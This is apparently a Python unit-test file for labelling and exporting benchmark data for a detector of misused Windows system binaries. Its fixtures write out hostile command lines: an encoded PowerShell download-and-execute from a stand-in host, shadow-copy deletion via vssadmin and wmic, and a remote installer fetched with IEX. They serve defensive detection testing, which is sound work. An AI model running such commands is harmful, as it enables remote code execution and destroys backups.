"""Integrity checks for controlled labels and the exported Table 12 files."""

import base64
import csv
import gzip
import json
from pathlib import Path
from tempfile import TemporaryDirectory
import unittest

from build_benchmarks_table12 import (
    ROOT,
    REPORT,
    ANNOTATIONS,
    TARGETS,
    sample_key,
    sha,
    load_csv,
    write_csv,
    protected,
    identity_check,
    remember_variant,
    representative_rank,
)
from table12_label_policy import decide
from src.data_loader import DataLoader
from src.enricher import ReferenceDatabase
from src.model import LOLBinDetector


def fixture(
    child="whoami.exe",
    command="whoami",
    parent="powershell.exe",
    parent_command="powershell",
):
    return {
        "DatasetId": "unit_fixture",
        "Image": "C:\\Windows\\System32\\" + child,
        "CommandLine": command,
        "ParentImage": "C:\\Windows\\System32\\" + parent,
        "ParentCommandLine": parent_command,
        "MicrosoftFilterBasis": "inferred",
        "SourceFile": "unit_fixture_only",
        "Computer": "test",
        "ProcessGuid": "fixture",
        "SourceRecord": 1,
    }


class AnnotationPolicyTests(unittest.TestCase):
    def test_incremental_and_full_source_order_choose_same_representative(self):
        for basis in ["hash", "inferred", "excluded"]:
            old = dict(
                fixture(),
                MicrosoftFilterBasis=basis,
                SourceFile="z.log",
                SourceRecord=1,
            )
            earlier = dict(old, SourceFile="a.log", SourceRecord=20)
            even_earlier = dict(earlier, SourceRecord=2)
            groups = []
            for order in [[old, earlier, even_earlier], [even_earlier, earlier, old]]:
                group = {"variants": []}
                for row in order:
                    remember_variant(group, row)
                groups.append(min(group["variants"], key=representative_rank))
            self.assertEqual(groups[0], groups[1])
            self.assertEqual(groups[0]["SourceRecord"], 2)

    def test_discovery_excluded_even_with_encoded_attacker_parent(self):
        payload = base64.b64encode(
            'IEX (New-Object Net.WebClient).DownloadString("https://invalid.test/p")'.encode(
                "utf-16-le"
            )
        ).decode()
        for child, command in [
            ("whoami.exe", "whoami"),
            ("net.exe", "net user"),
            ("netstat.exe", "netstat -an"),
        ]:
            self.assertIsNone(
                decide(
                    fixture(child, command, parent_command="powershell -enc " + payload)
                )["label"]
            )

    def test_certificate_backup_and_shadow_delete_are_unknown(self):
        for child, command in [
            ("certutil.exe", "certutil -backupdb C:\\backup"),
            ("vssadmin.exe", "vssadmin delete shadows /all /quiet"),
            ("wmic.exe", "wmic shadowcopy delete"),
        ]:
            self.assertIsNone(decide(fixture(child, command))["label"])

    def test_temporary_compilation_does_not_establish_maliciousness(self):
        row = fixture(
            "csc.exe",
            "csc /noconfig @C:\\Users\\u\\AppData\\Local\\Temp\\normal.cmdline",
            "sdiagnhost.exe",
            "sdiagnhost -Embedding",
        )
        self.assertIsNone(decide(row)["label"])

    def test_encoded_hello_world_and_management_wrapper_are_unknown(self):
        for code in [
            'Write-Host "Hello World"',
            "# Ansible exec_wrapper\n[ScriptBlock]::Create($code).Invoke()",
        ]:
            payload = base64.b64encode(code.encode("utf-16-le")).decode()
            self.assertIsNone(
                decide(fixture("powershell.exe", "powershell -enc " + payload))["label"]
            )

    def test_legitimate_framework_install_is_not_an_attack(self):
        command = 'powershell -c "IEX (IWR https://raw.githubusercontent.com/redcanaryco/invoke-atomicredteam/master/install-atomicredteam.ps1)"'
        self.assertIsNone(decide(fixture("powershell.exe", command))["label"])

    def test_bits_binary_extension_cannot_make_a_license_transfer_malicious(self):
        command = "C:\\Windows\\System32\\bitsadmin.exe /transfer job https://example.invalid/LICENSE.txt C:\\Temp\\license.txt"
        self.assertIsNone(decide(fixture("bitsadmin.exe", command))["label"])

    def test_dedup_ignores_host_guid_and_path_case_but_keeps_arguments(self):
        a = fixture("cmd.exe", "cmd /c payload1")
        b = dict(
            a,
            Computer="another",
            ProcessGuid="another",
            ParentImage=a["ParentImage"].upper(),
            Image=a["Image"].upper(),
        )
        self.assertEqual(sample_key(a), sample_key(b))
        self.assertNotEqual(
            sample_key(a), sample_key(dict(b, CommandLine="cmd /c payload2"))
        )

    def test_claimed_csv_identity_does_not_bypass_real_catalog(self):
        row = fixture("cmd.exe", "cmd /c x")
        row.update(
            EventID=1,
            Label=-1,
            ParentMicrosoftIdentity="verified",
            ChildMicrosoftIdentity="verified",
        )
        with self.assertRaisesRegex(ValueError, "excluded"):
            identity_check([row], ReferenceDatabase())

    def test_gzip_content_is_byte_reproducible(self):
        with TemporaryDirectory(dir=ROOT / "tmp") as folder:
            a, b = Path(folder) / "a.csv.gz", Path(folder) / "b.csv.gz"
            write_csv(a, [{"x": "command data only"}])
            write_csv(b, [{"x": "command data only"}])
            self.assertEqual(a.read_bytes(), b.read_bytes())


class BenchmarkExportTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.summary = json.loads(
            (REPORT / "build_summary.json").read_text(encoding="utf-8")
        )
        cls.refs = ReferenceDatabase(ROOT / "data/external")
        cls.model = LOLBinDetector.load(ROOT / "models/nextron.joblib")
        cls.annotations = json.loads(ANNOTATIONS.read_text(encoding="utf-8"))

    def test_counts_and_no_duplicate_triples(self):
        for r in self.summary:
            rows = load_csv(
                ROOT / "data/test/benchmarks" / (r["Dataset"] + "_table12.csv.gz")
            )
            self.assertEqual(len(rows), r["Total"])
            self.assertEqual(
                sum(row["Label"] == "-1" for row in rows), r["SelectedAttack"]
            )
            self.assertEqual(
                sum(row["Label"] == "1" for row in rows), TARGETS[r["Dataset"]][1]
            )
            self.assertEqual(len({sample_key(row) for row in rows}), len(rows))
            if r["Dataset"] != "botsv1":
                self.assertEqual(r["AttackShortfall"], 0)

    def test_every_selected_pair_reviewed_with_original_source_evidence(self):
        sources = {
            s["source"]: s["sha256"]
            for s in json.loads(
                (REPORT / "source_inventory.json").read_text(encoding="utf-8")
            )
        }
        for name in TARGETS:
            for row in load_csv(
                ROOT / "data/test/benchmarks" / (name + "_table12.csv.gz")
            ):
                a = self.annotations["samples"][row["SampleId"]]
                self.assertTrue(a["reviewed"])
                self.assertTrue(row["LabelReason"])
                self.assertTrue(row["LabelEvidence"])
                self.assertEqual(row["SourceSHA256"], sources[row["SourceFile"]])

    def test_mirrors_and_manifest_hashes_match(self):
        for r in self.summary:
            name = r["Dataset"] + "_table12.csv.gz"
            self.assertEqual(sha(ROOT / "data/test/benchmarks" / name), r["sha256"])
            self.assertEqual(
                sha(ROOT / "data/processed/test/benchmarks" / name), r["sha256"]
            )

    def test_reload_preserves_pair_commands_and_missing_parent_timestamps(self):
        for name in TARGETS:
            path = ROOT / "data/test/benchmarks" / (name + "_table12.csv.gz")
            rows, pairs = load_csv(path), DataLoader().load(path)
            self.assertEqual(len(rows), len(pairs))
            for row, pair in zip(rows, pairs):
                self.assertEqual(
                    (
                        row["Image"],
                        row["CommandLine"],
                        row["ParentImage"],
                        row["ParentCommandLine"],
                    ),
                    (
                        pair.child.image,
                        pair.child.command_line,
                        pair.parent.image,
                        pair.parent.command_line,
                    ),
                )
                if not row["ParentUtcTime"]:
                    self.assertIsNone(pair.parent.utc_time)

    def test_identity_and_training_disjointness(self):
        # Also ignore DatasetId so changing capture scopes cannot hide leakage.
        train_ids = {
            (str(i[1]).lower(), str(i[2]).lower())
            for i in self.model.training_identities
            if len(i) == 3
        }
        for name in TARGETS:
            path = ROOT / "data/test/benchmarks" / (name + "_table12.csv.gz")
            pairs = DataLoader().load(path)
            self.model.assert_disjoint(pairs)
            self.assertFalse(
                train_ids
                & {
                    (p.child.computer.lower(), p.child.process_guid.lower())
                    for p in pairs
                }
            )
            self.assertTrue(
                all(p.eligible for p in self.model.references.infer_microsoft(pairs))
            )

    def test_actual_evaluator_scored_every_row(self):
        with (REPORT / "evaluation_inferred/metrics.csv").open(encoding="utf-8") as f:
            metrics = list(csv.DictReader(f))
        self.assertEqual(len(metrics), 4)
        totals = {r["Dataset"] + "_table12": r["Total"] for r in self.summary}
        for r in metrics:
            self.assertEqual(int(r["Excluded"]), 0)
            self.assertEqual(int(r["Unlabeled"]), 0)
            self.assertEqual(
                sum(int(r[k]) for k in ["TN", "FP", "FN", "TP"]), totals[r["Dataset"]]
            )

    def test_original_nextron_artifacts_unchanged(self):
        self.assertEqual(len(protected()), 3)


if __name__ == "__main__":
    unittest.main(verbosity=2)
